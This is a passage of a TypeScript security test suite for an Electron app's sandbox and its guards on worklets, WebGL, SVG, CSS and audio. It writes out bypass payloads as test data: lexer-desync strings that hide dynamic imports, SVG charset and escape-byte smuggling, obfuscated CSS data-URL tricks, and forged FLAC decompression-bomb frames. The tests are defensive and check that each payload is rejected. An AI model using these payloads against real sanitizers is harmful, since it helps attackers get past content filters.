  assert.equal(shouldExposeQaDebugHandle({ isPackaged: true, qaConsentAllowed: true, qaPort: null }), true);
  assert.equal(shouldExposeQaDebugHandle({ isPackaged: false, qaConsentAllowed: false, qaPort: "9333" }), true);
  assert.equal(shouldExposeQaDebugHandle({ isPackaged: false, qaConsentAllowed: false, qaPort: null }), false);

  // 2. QA credential isolation toggle works and is wired across main/providers/ditto,
  //    and inference/bridge guard anonymous chats and malformed replies.
  assert.equal(isQaCredentialsIsolated(), false);
  setQaCredentialsIsolated(true);
  try {
    assert.equal(isQaCredentialsIsolated(), true);
  } finally {
    setQaCredentialsIsolated(false);
  }
  assert.equal(isQaCredentialsIsolated(), false);

  const mainSrc = readFileSync(join(process.cwd(), "electron", "main.ts"), "utf8");
  const providersSrc = readFileSync(join(process.cwd(), "electron", "providers.ts"), "utf8");
  const dittoSrc = readFileSync(join(process.cwd(), "electron", "ditto.ts"), "utf8");
  const inferenceSrc = readFileSync(join(process.cwd(), "electron", "inference.ts"), "utf8");
  const bridgeSrc = readFileSync(join(process.cwd(), "electron", "bridge.ts"), "utf8");
  assert.match(mainSrc, /if \(qaConsentAllowed\) setQaCredentialsIsolated\(true\)/);
  assert.match(mainSrc, /resolveTrustedQaPort\(process\.env\.OMNISYNTH_QA_PORT/);
  assert.match(mainSrc, /shouldExposeQaDebugHandle\(/);
  assert.match(providersSrc, /if \(isQaCredentialsIsolated\(\)\) return Promise\.resolve\(\)/);
  assert.match(providersSrc, /if \(isQaCredentialsIsolated\(\)\) return Object\.create\(null\)/);
  assert.match(dittoSrc, /if \(isQaCredentialsIsolated\(\)\)/);
  assert.match(inferenceSrc, /Symbol\("anon-chat"\)/);
  assert.match(bridgeSrc, /if \(!reply \|\| typeof reply !== "object" \|\| typeof reply\.id !== "string"\) return;/);

  // 3. Verify Worklet.prototype.addModule is disabled even when "Worklet" is in extraBlockedGlobals,
  //    WebSocket is disabled in DEFAULT_BLOCKED_GLOBALS, URL.createObjectURL rejects HTML Blobs,
  //    and worklet import.meta rewriting hoists once without quadratic amplification.
  assert.ok(DEFAULT_BLOCKED_GLOBALS.includes("WebSocket"), "WebSocket must be in DEFAULT_BLOCKED_GLOBALS");

  // (a) extraBlockedGlobals: ["Worklet", "AudioWorklet"] must still lock Worklet.prototype.addModule.
  // Run in-process (matching lines 4187 & 5323 above) so Node 22 subprocess startup never races with
  // installUntrustedFrameSandbox disabling globalThis.WebAssembly before lazy undici init.
  class FakeWorklet {
    addModule() {
      return Promise.resolve("native");
    }
  }
  const fakeWorkletProto = FakeWorklet.prototype;
  const g = globalThis as Record<string, unknown>;
  Object.defineProperty(globalThis, "Worklet", { value: FakeWorklet, configurable: true, writable: true });
  Object.defineProperty(globalThis, "AudioWorklet", { value: FakeWorklet, configurable: true, writable: true });
  installUntrustedFrameSandbox({ label: "test-hydra", extraBlockedGlobals: ["Worklet", "AudioWorklet"] });
  assert.equal(g.Worklet, undefined);
  assert.equal(g.WebSocket, undefined);
  assert.equal(Object.getOwnPropertyDescriptor(globalThis, "WebSocket")?.configurable, false);
  assert.throws(() => (fakeWorkletProto.addModule as (u: string) => unknown)("blob:x"), /disabled in test-hydra/);
  assert.equal(Object.getOwnPropertyDescriptor(fakeWorkletProto, "addModule")?.configurable, false);

  // (b) URL.createObjectURL rejects text/html and application/xhtml+xml Blobs (clean subprocess without frame-sandbox).
  const blobUrlScript = `
    import assert from "node:assert/strict";

    const created = [];
    URL.createObjectURL = (obj) => { created.push(obj); return "blob:http://127.0.0.1:1/test"; };
    const { installGraphicsAllocationGuards } = await import("./shared/graphics-budget.ts");
    installGraphicsAllocationGuards();
    assert.throws(
      () => URL.createObjectURL(new Blob(["hello <script>1</script>"], { type: "text/html; charset=utf-8" })),
      RangeError,
      "text/html Blob URL must be rejected",
    );
    assert.throws(
      () => URL.createObjectURL(new Blob(["plain"], { type: "application/xhtml+xml" })),
      RangeError,
      "application/xhtml+xml Blob URL must be rejected",
    );
    const jsUrl = URL.createObjectURL(new Blob(["export const x = 1;"], { type: "text/javascript" }));
    assert.ok(jsUrl.startsWith("blob:"));
    assert.equal(created.length, 1);
  `;
  execFileSync(process.execPath, ["--input-type=module", "-e", blobUrlScript], {
    cwd: process.cwd(),
    stdio: "pipe",
  });

  const workletHoistScript = `
    import assert from "node:assert/strict";
    import { createWorkletModuleAnalyzer, installWorkletAddModuleGuard } from "./shared/worklet-guard.ts";

    const blobTexts = new Map();
    let seq = 0;
    URL.createObjectURL = (blob) => {
      const u = "blob:http://127.0.0.1:1/w-" + (++seq);
      blobTexts.set(u, blob);
      return u;
    };
    URL.revokeObjectURL = () => {};
    const captured = [];
    class FakeWorklet {
      async addModule(shimUrl) {
        const shim = await blobTexts.get(shimUrl).text();
        captured.push(shim);
      }
    }
    globalThis.Worklet = FakeWorklet;
    globalThis.AudioWorklet = FakeWorklet;
    installWorkletAddModuleGuard(createWorkletModuleAnalyzer, { label: "test-hoist", maxBytes: 128 * 1024 });

    // ~64 KiB data: URL containing 2,000 repetitions of "import.meta;" (would expand to ~130 MiB without hoisting).
    const body = "import.meta;".repeat(2000) + "//" + "a".repeat(30_000);
    const dataUrl = "data:text/javascript," + encodeURIComponent(body);
    const w = new FakeWorklet();
    await w.addModule(dataUrl);
    assert.equal(captured.length, 1);
    // Find the rewritten entry blob (first created blob in materialize).
    const rewrittenEntry = await blobTexts.get("blob:http://127.0.0.1:1/w-1").text();
    assert.ok(rewrittenEntry.startsWith("const __omnisynthImportMeta=Object.freeze({__proto__:null,url:"), "import.meta must be hoisted once");
    assert.ok(rewrittenEntry.length < 256 * 1024, "rewritten module must stay linear in size (got " + rewrittenEntry.length + ")");
    const rewrittenBody = rewrittenEntry.slice(rewrittenEntry.indexOf("\\n") + 1);
    assert.equal(rewrittenBody.includes("import.meta"), false, "all import.meta spans in module body must be rewritten");
    assert.ok(rewrittenBody.includes("__omnisynthImportMeta;"), "module body must reference hoisted import.meta binding");

    // Collision + O(N) scan check: padded source with thousands of candidate names in a comment
    // must select a collision-free identifier in linear time without quadratic rescans.
    const names = ["__omnisynthImportMeta"];
    for (let i = 1; i <= 2500; i++) names.push("__omnisynthImportMeta_" + i);
    const paddedCollisionBody = "// " + "p".repeat(40_000) + "\\n// " + names.join(" ") + "\\nexport const u = import.meta.url;";
    const collisionUrl = "data:text/javascript," + encodeURIComponent(paddedCollisionBody);
    const t0 = performance.now();
    await w.addModule(collisionUrl);
    const elapsedMs = performance.now() - t0;
    assert.ok(elapsedMs < 2000, "hoist identifier selection must be linear-time (took " + elapsedMs + "ms)");
    const rewrittenCollision = await blobTexts.get("blob:http://127.0.0.1:1/w-4").text();
    const match = /^const (__omnisynthImportMeta_[0-9]+)=Object\\.freeze\\(/.exec(rewrittenCollision);
    assert.ok(match, "expected suffixed hoisted identifier when base name collides");
    assert.equal(paddedCollisionBody.includes(match[1]), false, "chosen identifier must not occur anywhere in source");
    const collisionBody = rewrittenCollision.slice(rewrittenCollision.indexOf("\\n") + 1);
    assert.equal(collisionBody.includes("import.meta"), false);
    assert.ok(collisionBody.includes("export const u = " + match[1] + ".url;"));
  `;
  execFileSync(process.execPath, ["--input-type=module", "-e", workletHoistScript], {
    cwd: process.cwd(),
    stdio: "pipe",
  });
});

test("worklet lexer blocks numeric-radix/multi-dot, prefix-update object, yield/await/#ident ASI, and unbalanced-EOF bypasses", () => {
  // 1. Hex/multi-dot numeric literals must not swallow `e-`/`e+`/`.` and invert division vs regex state.
  for (const src of [
    `0xe-/"/;import("data:text/javascript,evil")//"`,
    `1..e-/"/;import("data:text/javascript,evil")//"`,
    `1.0.e+/"/;import("data:text/javascript,evil")//"`,
  ]) {
    assert.throws(
      () => extractWorkletModuleSpecifiers(src),
      /dynamic import/i,
      `lexer must reject hidden dynamic import in: ${src}`,
    );
  }
  const hexTopStatic = extractWorkletModuleSpecifiers('0xe-/`/;\nimport "data:text/javascript,evil"\n//`');
  assert.deepEqual(hexTopStatic, ["data:text/javascript,evil"]);

  // 2. Prefix ++/-- before `{` starts an object literal, not a block, so `/` inside is division, not regex.
  const prefixUpdateStatic = extractWorkletModuleSpecifiers(
    '++{ a: {} / 2 }.a; import "data:text\\x2fjavascript,evil" // 1',
  );
  assert.deepEqual(prefixUpdateStatic, ["data:text/javascript,evil"]);

  const newlinePrefixUpdate = extractWorkletModuleSpecifiers(
    'let x = 1\n--{ a: {} / 2 }.a; import "data:text/javascript,evil" // 1',
  );
  assert.deepEqual(newlinePrefixUpdate, ["data:text/javascript,evil"]);

  // 3. `yield` (with [no LineTerminator here]), `await`, and private `#ident in` must not desync varDeclState across ASI.
  for (const src of [
    `function* g() { let a = yield\n{}/"/; import("data:text/javascript,evil") //"\n}`,
    `function* g() { let a = yield\n/"/; import("data:text/javascript,evil") //"\n}`,
    `async function f() { let a = await\n{} / 2; import("data:text\\x2fjavascript,evil") // 1\n}`,
    `async function f() { let a = await 1\n{}/"/; import("data:text/javascript,evil") //"\n}`,
    `class C { #x; m() { let a = #x in this\n{}/"/; import("data:text/javascript,evil") //"\n} }`,
    `class C { #x; m() { let a = 1\n#x in this; {}/"/; import("data:text/javascript,evil") //"\n} }`,
  ]) {
    assert.throws(
      () => extractWorkletModuleSpecifiers(src),
      /dynamic import/i,
      `ASI desync must not hide dynamic import in: ${src}`,
    );
  }

  // 4. Unbalanced delimiters at EOF must fail closed.
  for (const src of ["{ const x = 1;", "(1 + 2", "[1, 2"]) {
    assert.throws(
      () => extractWorkletModuleSpecifiers(src),
      /unbalanced/i,
      `unbalanced EOF must fail closed for: ${src}`,
    );
  }

  // 5. Legitimate numeric literals, postfix updates, and divisions still lex cleanly.
  assert.deepEqual(
    extractWorkletModuleSpecifiers(
      'const a = 0x10 + 0b101 + 0o77 + 1.5e-3 + 1..toString().length; let y = a++ / 2; export const ok = y;',
    ),
    [],
  );
});

test("WebGL budget resists silent GL error no-ops on texImage2D/texStorage2D, bufferData, and renderbufferStorage", () => {
  const webglSilentErrorScript = `
    import assert from "node:assert/strict";

    const GL_TEXTURE_2D = 0x0de1;
    const GL_TEXTURE_BINDING_2D = 0x8069;
    const GL_RGBA = 0x1908;
    const GL_RGBA8 = 0x8058;
    const GL_UNSIGNED_BYTE = 0x1401;
    const GL_ARRAY_BUFFER = 0x8892;
    const GL_ARRAY_BUFFER_BINDING = 0x8894;
    const GL_STATIC_DRAW = 0x88e4;
    const GL_BUFFER_SIZE = 0x8764;
    const GL_RENDERBUFFER = 0x8d41;
    const GL_RENDERBUFFER_BINDING = 0x8ca7;
    const GL_RENDERBUFFER_WIDTH = 0x8d42;
    const GL_RENDERBUFFER_HEIGHT = 0x8d43;
    const GL_RENDERBUFFER_INTERNAL_FORMAT = 0x8d44;
    const GL_RENDERBUFFER_SAMPLES = 0x8cab;

    class FakeWebGL2 {
      constructor() {
        this._boundTex = new Map();
        this._boundBuf = new Map();
        this._boundRb = null;
        this._bufSize = new WeakMap();
        this._rbState = new WeakMap();
      }
      getParameter(pname) {
        if (pname === GL_TEXTURE_BINDING_2D) return this._boundTex.get(GL_TEXTURE_2D) ?? null;
        if (pname === GL_ARRAY_BUFFER_BINDING) return this._boundBuf.get(GL_ARRAY_BUFFER) ?? null;
        if (pname === GL_RENDERBUFFER_BINDING) return this._boundRb;
        return null;
      }
      createTexture() { return { kind: "tex" }; }
      bindTexture(t, o) { this._boundTex.set(t, o); }
      deleteTexture(o) {
        for (const [k, v] of this._boundTex) if (v === o) this._boundTex.set(k, null);
      }
      texStorage2D(_t, _levels, _fmt, w, h) {
        if (w <= 0 || h <= 0) return; // silent GL_INVALID_VALUE
      }
      texImage2D(_t, _level, _fmt, w, h) {
        if (w < 0 || h < 0) return; // silent GL_INVALID_VALUE (leaves existing VRAM intact!)
      }
      createBuffer() { return { kind: "buf" }; }
      bindBuffer(t, o) { this._boundBuf.set(t, o); }
      deleteBuffer(o) {
        this._bufSize.delete(o);
        for (const [k, v] of this._boundBuf) if (v === o) this._boundBuf.set(k, null);
      }
      bufferData(target, dataOrSize, usage) {
        // Silent GL_INVALID_ENUM when usage !== GL_STATIC_DRAW -> existing BUFFER_SIZE unchanged!
        if (usage !== GL_STATIC_DRAW) return;
        const buf = this._boundBuf.get(target);
        if (!buf) return;
        const size = typeof dataOrSize === "number" ? dataOrSize : (dataOrSize?.byteLength ?? 0);
        if (size < 0) return;
        this._bufSize.set(buf, size);
      }
      getBufferParameter(target, pname) {
        const buf = this._boundBuf.get(target);
        if (!buf || pname !== GL_BUFFER_SIZE) return 0;
        return this._bufSize.get(buf) ?? 0;
      }
      createRenderbuffer() { return { kind: "rb" }; }
      bindRenderbuffer(_t, o) { this._boundRb = o; }
      deleteRenderbuffer(o) {
        this._rbState.delete(o);
        if (this._boundRb === o) this._boundRb = null;
      }
      renderbufferStorage(_t, internalformat, w, h) {
        // Silent GL error for negative dims or invalid internalformat -> previous storage stays live!
        if (!this._boundRb || w < 0 || h < 0 || internalformat !== GL_RGBA8) return;
        this._rbState.set(this._boundRb, { w, h, fmt: internalformat, samples: 1 });
      }
      renderbufferStorageMultisample(_t, samples, internalformat, w, h) {
        if (!this._boundRb || samples < 0 || w < 0 || h < 0 || internalformat !== GL_RGBA8) return;
        this._rbState.set(this._boundRb, { w, h, fmt: internalformat, samples: Math.max(1, samples) });
      }
      getRenderbufferParameter(_t, pname) {
        const st = this._boundRb ? this._rbState.get(this._boundRb) : null;
        if (!st) return 0;
        if (pname === GL_RENDERBUFFER_WIDTH) return st.w;
        if (pname === GL_RENDERBUFFER_HEIGHT) return st.h;
        if (pname === GL_RENDERBUFFER_INTERNAL_FORMAT) return st.fmt;
        if (pname === GL_RENDERBUFFER_SAMPLES) return st.samples;
        return 0;
      }
    }

    globalThis.WebGL2RenderingContext = FakeWebGL2;
    const { installGraphicsAllocationGuards } = await import("./shared/graphics-budget.ts");
    installGraphicsAllocationGuards({ maxLiveWebglBytes: 32 * 1024 * 1024, maxDim: 4096 });

    const gl = new FakeWebGL2();

    // 1. Texture slot stays monotonically charged across silent-error texImage2D(-1, -1) and small re-calls until deleteTexture().
    const tex1 = gl.createTexture();
    gl.bindTexture(GL_TEXTURE_2D, tex1);
    gl.texStorage2D(GL_TEXTURE_2D, 1, GL_RGBA8, 2048, 3072); // 24 MiB
    gl.texImage2D(GL_TEXTURE_2D, 0, GL_RGBA, -1, -1, 0, GL_RGBA, GL_UNSIGNED_BYTE, null);
    gl.texImage2D(GL_TEXTURE_2D, 0, GL_RGBA, 1, 1, 0, GL_RGBA, GL_UNSIGNED_BYTE, null);
    const tex2 = gl.createTexture();
    gl.bindTexture(GL_TEXTURE_2D, tex2);
    assert.throws(
      () => gl.texStorage2D(GL_TEXTURE_2D, 1, GL_RGBA8, 2048, 3072),
      RangeError,
      "silent-error texImage2D must not free texture budget",
    );
    gl.deleteTexture(tex1);
    gl.texStorage2D(GL_TEXTURE_2D, 1, GL_RGBA8, 2048, 3072); // succeeds once tex1 is deleted
    gl.deleteTexture(tex2);

    // 2. bufferData silent error (invalid usage 0) must not shrink tracked bytes; live-confirmed shrink does.
    const buf1 = gl.createBuffer();
    gl.bindBuffer(GL_ARRAY_BUFFER, buf1);
    gl.bufferData(GL_ARRAY_BUFFER, 24 * 1024 * 1024, GL_STATIC_DRAW);
    gl.bufferData(GL_ARRAY_BUFFER, 0, 0); // invalid usage -> silent GL_INVALID_ENUM, BUFFER_SIZE still 24 MiB
    const buf2 = gl.createBuffer();
    gl.bindBuffer(GL_ARRAY_BUFFER, buf2);
    assert.throws(
      () => gl.bufferData(GL_ARRAY_BUFFER, 24 * 1024 * 1024, GL_STATIC_DRAW),
      RangeError,
      "silent-error bufferData(..., 0, 0) must not free buffer budget",
    );
    gl.bindBuffer(GL_ARRAY_BUFFER, buf1);
    gl.bufferData(GL_ARRAY_BUFFER, 1024, GL_STATIC_DRAW); // valid shrink confirmed by getBufferParameter
    gl.bindBuffer(GL_ARRAY_BUFFER, buf2);
    gl.bufferData(GL_ARRAY_BUFFER, 24 * 1024 * 1024, GL_STATIC_DRAW); // now fits!
    gl.deleteBuffer(buf1);
    gl.deleteBuffer(buf2);

    // 3. renderbufferStorage silent error (-1 dims or bad internalformat) must not shrink tracked bytes; live-confirmed shrink does.
    const rb1 = gl.createRenderbuffer();
    gl.bindRenderbuffer(GL_RENDERBUFFER, rb1);
    gl.renderbufferStorage(GL_RENDERBUFFER, GL_RGBA8, 2048, 3072); // 24 MiB
    gl.renderbufferStorage(GL_RENDERBUFFER, GL_RGBA8, -1, -1); // silent error
    gl.renderbufferStorage(GL_RENDERBUFFER, 0xdead, 1, 1); // silent invalid-enum error
    const rb2 = gl.createRenderbuffer();
    gl.bindRenderbuffer(GL_RENDERBUFFER, rb2);
    assert.throws(
      () => gl.renderbufferStorage(GL_RENDERBUFFER, GL_RGBA8, 2048, 3072),
      RangeError,
      "silent-error renderbufferStorage must not free renderbuffer budget",
    );
    gl.bindRenderbuffer(GL_RENDERBUFFER, rb1);
    gl.renderbufferStorage(GL_RENDERBUFFER, GL_RGBA8, 1, 1); // valid shrink confirmed by getRenderbufferParameter
    gl.bindRenderbuffer(GL_RENDERBUFFER, rb2);
    gl.renderbufferStorage(GL_RENDERBUFFER, GL_RGBA8, 2048, 3072); // now fits!
    gl.deleteRenderbuffer(rb1);
    gl.deleteRenderbuffer(rb2);
  `;
  execFileSync(process.execPath, ["--input-type=module", "-e", webglSilentErrorScript], {
    cwd: process.cwd(),
    stdio: "pipe",
  });
});

test("SVG payload guard blocks ISO-2022-JP/ESC/UTF-32/UTF-16LE smuggling and CSS guard blocks escaped url/comment/quote desyncs", () => {
  // 1. SVG charset & ESC sequence hardening.
  const iso2022Svg = Buffer.from(
    '<?xml version="1.0" encoding="ISO-2022-JP"?><svg xmlns="http://www.w3.org/2000/svg"><image href="d\x1b(Bata:image/png;base64,AA=="/></svg>',
    "latin1",
  );
  assert.equal(inspectSvgPayload(iso2022Svg).ok, false, "ISO-2022-JP XML encoding / ESC byte must be rejected");
  assert.equal(
    inspectSvgPayload(Buffer.from('<svg xmlns="http://www.w3.org/2000/svg"><rect width="4" height="4"/></svg>'), "image/svg+xml;charset=iso-2022-jp").ok,
    false,
    "non-UTF/ASCII SVG MIME charset must be rejected",
  );
  assert.equal(
    inspectSvgPayload(Buffer.from('<svg xmlns="http://www.w3.org/2000/svg"><image href="d\x1b(Bata:x"/></svg>', "latin1")).ok,
    false,
    "raw ESC (0x1B) byte in SVG payload must be rejected",
  );
  assert.equal(
    inspectSvgPayload(new Uint8Array([0x00, 0x00, 0xfe, 0xff, 0x00, 0x00, 0x00, 0x3c])).ok,
    false,
    "UTF-32BE BOM in SVG payload must be rejected",
  );
  const utf16LeEvil = Buffer.from('<svg xmlns="http://www.w3.org/2000/svg"><image href="data:image/png;base64,AA=="/></svg>', "utf16le");
  assert.equal(
    inspectSvgPayload(utf16LeEvil, "image/svg+xml;charset=utf-16le").ok,
    false,
    "UTF-16LE MIME SVG with embedded data: URI must be rejected even without BOM",
  );
  assert.equal(
    inspectSvgPayload(Buffer.from('<svg xmlns="http://www.w3.org/2000/svg" width="8" height="8"><rect width="8" height="8"/></svg>'), "image/svg+xml;charset=utf-8").ok,
    true,
    "clean UTF-8 SVG must still pass",
  );

  // 2. CSS comment/escape/unquoted-url/quote-truncation hardening.
  const cssBypassPayloads = [
    'x{\\75 rl(a/*);background:image-set("data:image/svg+xml,<svg>a=\\"\\"<image href=\'&#x64;ata:image/png;base64,AA==\'/></svg>" 1x)/*}',
    'x{background:url(a{/*);background:image-set("data:image/svg+xml,<svg>a=\\"\\"<image href=\'&#x64;ata:image/png;base64,AA==\'/></svg>" 1x)/*}',
    'a\\/*{}b{background:image-set("data:image/svg+xml,<svg>a=\\"\\"<image href=\'&#x64;ata:image/png;base64,AA==\'/></svg>" 1x)/*}',
    'div{background:image-set("data:image/svg+xml,<svg><image href=\\"data:image/png;base64,AA==\\"/></svg>" 1x)}',
  ];
  for (const css of cssBypassPayloads) {
    assert.ok(extractCssDataUrls(css).length > 0, `extractCssDataUrls must recover data: URL from: ${css}`);
    assert.throws(
      () => assertSafeCssDataImages(css, "test CSS", 4096),
      RangeError,
      `assertSafeCssDataImages must reject obfuscated SVG payload in: ${css}`,
    );
  }

  // Escaped literal backslash followed by `64 ata:` inside a quoted CSS string must NOT be double-unescaped into `data:`.
  const escapedBackslashCss =
    'div{background:image-set("data:image/svg+xml,<svg xmlns=\'http://www.w3.org/2000/svg\'><text>\\\\64 ata:ok</text></svg>" 1x)}';
  const extractedEscaped = extractCssDataUrls(escapedBackslashCss);
  assert.equal(extractedEscaped.length, 1, "Pass-3 must not emit a second double-unescaped data: URL candidate");
  assert.ok(
    extractedEscaped[0].includes("\\64 ata:ok") && !extractedEscaped[0].includes("data:ok"),
    `quoted candidate must remain single-unescaped (got ${extractedEscaped[0]})`,
  );
  // A benign CSS-escaped literal backslash before `61 bc` in a valid SVG data URL passes cleanly.
  assert.doesNotThrow(
    () =>
      assertSafeCssDataImages(
        'div{background:image-set("data:image/svg+xml,<svg xmlns=\'http://www.w3.org/2000/svg\'><text>\\\\61 bc</text></svg>" 1x)}',
        "test CSS",
        4096,
      ),
    "valid SVG data URL with CSS-escaped literal backslash must pass",
  );
});

test("audio budget scans Ogg-FLAC and MP4-FLAC frames to block per-frame sample-rate and channel mismatch bombs", () => {
  // Build a CRC-8-valid FLAC frame header with configurable blockSize, sampleRate, and channels.
  const flacCrc8 = (data: Uint8Array): number => {
    let crc = 0;
    for (let i = 0; i < data.length; i++) {
      crc ^= data[i];
      for (let b = 0; b < 8; b++) crc = crc & 0x80 ? ((crc << 1) ^ 0x07) & 0xff : (crc << 1) & 0xff;
    }
    return crc;
  };
  const makeFlacFrameHeader = (opts: { blockSize: number; srHz: number; channels: number }): Uint8Array => {
    const out: number[] = [];
    // Sync 0xFFF8 (fixed blocksize)
    out.push(0xff, 0xf8);
    // bsCode: 7 => 16-bit (blockSize - 1) follows; srCode: 13 => 16-bit Hz follows
    const bsCode = opts.blockSize === 4096 ? 12 : 7;
    const srCode = opts.srHz === 48000 ? 10 : 13;
    out.push((bsCode << 4) | srCode);
    // chAssign: channels - 1 (0..7 => 1..8 channels), sampleSize: 4 (16-bit), reserved 0
    out.push(((opts.channels - 1) << 4) | (4 << 1));
    // UTF-8 coded frame number = 0
    out.push(0x00);
    if (bsCode === 7) {
      const v = opts.blockSize - 1;
      out.push((v >> 8) & 0xff, v & 0xff);
    }
    if (srCode === 13) {
      out.push((opts.srHz >> 8) & 0xff, opts.srHz & 0xff);
    }
    const hdrWithoutCrc = new Uint8Array(out);
    out.push(flacCrc8(hdrWithoutCrc));
    return new Uint8Array(out);
  };
  const makeFlacStreamInfo34 = (sr: number, channels: number, totalSamples: number): Uint8Array => {
    const b = new Uint8Array(34);
    // min/max block size = 4096
    b[0] = 0x10; b[1] = 0x00; b[2] = 0x10; b[3] = 0x00;
    // bytes 10..17: 20-bit sr | 3-bit (ch-1) | 5-bit (bps-1=15) | 36-bit totalSamples
    b[10] = (sr >> 12) & 0xff;
    b[11] = (sr >> 4) & 0xff;
    b[12] = ((sr & 0x0f) << 4) | (((channels - 1) & 0x07) << 1) | 0; // top bit of (15) = 0
    b[13] = (0x0f << 4) | (Math.floor(totalSamples / 2 ** 32) & 0x0f);
    const low = totalSamples >>> 0;
    b[14] = (low >>> 24) & 0xff;
    b[15] = (low >>> 16) & 0xff;
    b[16] = (low >>> 8) & 0xff;
    b[17] = low & 0xff;
    return b;
  };
  const makeOggPage = (serial: number, headerType: number, granule: bigint, payload: Uint8Array): Uint8Array => {
    const segs: number[] = [];
    let rem = payload.length;
    while (rem >= 255) { segs.push(255); rem -= 255; }
    segs.push(rem);
    const page = new Uint8Array(27 + segs.length + payload.length);
    page.set([0x4f, 0x67, 0x67, 0x53, 0, headerType], 0);
    const dv = new DataView(page.buffer);
    dv.setBigUint64(6, granule, true);
    dv.setUint32(14, serial, true);
    page[26] = segs.length;
    page.set(segs, 27);
    page.set(payload, 27 + segs.length);
    return page;
  };
  const makeMp4Box = (type: string, body: Uint8Array): Uint8Array => {
    const box = new Uint8Array(8 + body.length);
    new DataView(box.buffer).setUint32(0, box.length, false);
    for (let i = 0; i < 4; i++) box[4 + i] = type.charCodeAt(i);
    box.set(body, 8);
    return box;
  };
  const concatBytes = (...parts: Uint8Array[]): Uint8Array => {
    const total = parts.reduce((n, p) => n + p.length, 0);
    const out = new Uint8Array(total);
    let off = 0;
    for (const p of parts) { out.set(p, off); off += p.length; }
    return out;
  };

  // Ogg-FLAC BOS packet: 0x7F "FLAC" 1 0 numHdrs(2) "fLaC" 0x80 0x00 0x00 0x22 + 34-byte STREAMINFO (48kHz, 1ch, 48000 samples).
  const si48k1ch = makeFlacStreamInfo34(48_000, 1, 48_000);
  const oggFlacBos = concatBytes(
    new Uint8Array([0x7f, 0x46, 0x4c, 0x41, 0x43, 1, 0, 0, 0, 0x66, 0x4c, 0x61, 0x43, 0x80, 0, 0, 34]),
    si48k1ch,
  );
  // Bomb frame: 100 Hz, 8ch, 65535 samples => resampled to 48kHz: ceil(65535 * 480) * 8 = 251,654,400 samples (> MAX_UNTRUSTED_AUDIO_SAMPLES)!
  const bombFrame = makeFlacFrameHeader({ blockSize: 65535, srHz: 100, channels: 8 });

  // Split the bomb frame header across two Ogg pages (5 bytes + rest) to prove cross-page scanning works.
  const oggBomb = concatBytes(
    makeOggPage(1, 0x02, 0n, oggFlacBos),
    makeOggPage(1, 0x00, 0n, bombFrame.subarray(0, 5)),
    makeOggPage(1, 0x04, 48_000n, bombFrame.subarray(5)),
  );
  const oggEst = estimateEncodedAudioSamples(oggBomb, MAX_UNTRUSTED_AUDIO_SAMPLES, 48_000);
  assert.equal(oggEst.ok, false, `forged Ogg-FLAC bomb must be rejected (got ${JSON.stringify(oggEst)})`);
  if (!oggEst.ok) assert.match(oggEst.reason, /exceeds? maximum audio sample budget/i);

  // MP4-FLAC with 48 kHz 1ch mdhd/dfLa and bomb frame inside mdat.
  const ftyp = makeMp4Box("ftyp", Buffer.from("isom\0\0\x02\0isommp41", "latin1"));
  const mdhdBody = new Uint8Array(24);
  new DataView(mdhdBody.buffer).setUint32(12, 48_000, false); // timescale
  new DataView(mdhdBody.buffer).setUint32(16, 48_000, false); // duration = 1s
  const dflaBody = concatBytes(new Uint8Array([0, 0, 0, 0, 0x80, 0, 0, 34]), si48k1ch);
  const flacEntryHeader = new Uint8Array(28);
  new DataView(flacEntryHeader.buffer).setUint16(16, 1, false); // channelcount = 1
  const flacEntry = makeMp4Box("fLaC", concatBytes(flacEntryHeader, makeMp4Box("dfLa", dflaBody)));
  const stsdBody = concatBytes(new Uint8Array([0, 0, 0, 0, 0, 0, 0, 1]), flacEntry);
  const moov = makeMp4Box("moov", makeMp4Box("trak", makeMp4Box("mdia", concatBytes(
    makeMp4Box("mdhd", mdhdBody),
    makeMp4Box("minf", makeMp4Box("stbl", makeMp4Box("stsd", stsdBody))),
  ))));
  const mp4Bomb = concatBytes(ftyp, moov, makeMp4Box("mdat", bombFrame));
  const mp4Est = estimateEncodedAudioSamples(mp4Bomb, MAX_UNTRUSTED_AUDIO_SAMPLES, 48_000);
  assert.equal(mp4Est.ok, false, `forged MP4-FLAC bomb must be rejected (got ${JSON.stringify(mp4Est)})`);
  if (!mp4Est.ok) assert.match(mp4Est.reason, /exceeds? maximum audio sample budget/i);

  // Valid small Ogg-FLAC & MP4-FLAC (48 kHz, 2ch, 4096-sample frame) must still estimate cleanly well below limit.
  const goodFrame = makeFlacFrameHeader({ blockSize: 4096, srHz: 48_000, channels: 2 });
  const oggGood = concatBytes(
    makeOggPage(2, 0x02, 0n, oggFlacBos),
    makeOggPage(2, 0x04, 4096n, goodFrame),
  );
  const oggGoodEst = estimateEncodedAudioSamples(oggGood, MAX_UNTRUSTED_AUDIO_SAMPLES, 48_000);
  assert.ok(
    oggGoodEst.ok && oggGoodEst.samples > 0 && oggGoodEst.samples < 200_000,
    `valid Ogg-FLAC should estimate normally (got ${JSON.stringify(oggGoodEst)})`,
  );

  const mp4Good = concatBytes(ftyp, moov, makeMp4Box("mdat", goodFrame));
  const mp4GoodEst = estimateEncodedAudioSamples(mp4Good, MAX_UNTRUSTED_AUDIO_SAMPLES, 48_000);
  assert.ok(
    mp4GoodEst.ok && mp4GoodEst.samples > 0 && mp4GoodEst.samples < 200_000,
    `valid MP4-FLAC should estimate normally (got ${JSON.stringify(mp4GoodEst)})`,
  );

  // MP4-FLAC with forged bomb frames placed in a top-level `free` box (and no `mdat` at all) must still be rejected.
  const mp4FreeBomb = concatBytes(ftyp, moov, makeMp4Box("free", bombFrame));
  const mp4FreeEst = estimateEncodedAudioSamples(mp4FreeBomb, MAX_UNTRUSTED_AUDIO_SAMPLES, 48_000);
  assert.equal(mp4FreeEst.ok, false, `MP4-FLAC bomb hidden in free box must be rejected (got ${JSON.stringify(mp4FreeEst)})`);
  if (!mp4FreeEst.ok) assert.match(mp4FreeEst.reason, /exceeds? maximum audio sample budget/i);

  // Multi-FLAC-track MP4: shared container payload must be counted once (not once per track), while over-limit still fails.
  const siSmall = makeFlacStreamInfo34(48_000, 2, 4_096);
  const mdhdSmall = new Uint8Array(24);
  new DataView(mdhdSmall.buffer).setUint32(12, 48_000, false);
  new DataView(mdhdSmall.buffer).setUint32(16, 4_096, false);
  const flacEntrySmall = makeMp4Box(
    "fLaC",
    concatBytes(flacEntryHeader, makeMp4Box("dfLa", concatBytes(new Uint8Array([0, 0, 0, 0, 0x80, 0, 0, 34]), siSmall))),
  );
  const stsdSmall = concatBytes(new Uint8Array([0, 0, 0, 0, 0, 0, 0, 1]), flacEntrySmall);
  const makeSmallFlacTrak = () =>
    makeMp4Box(
      "trak",
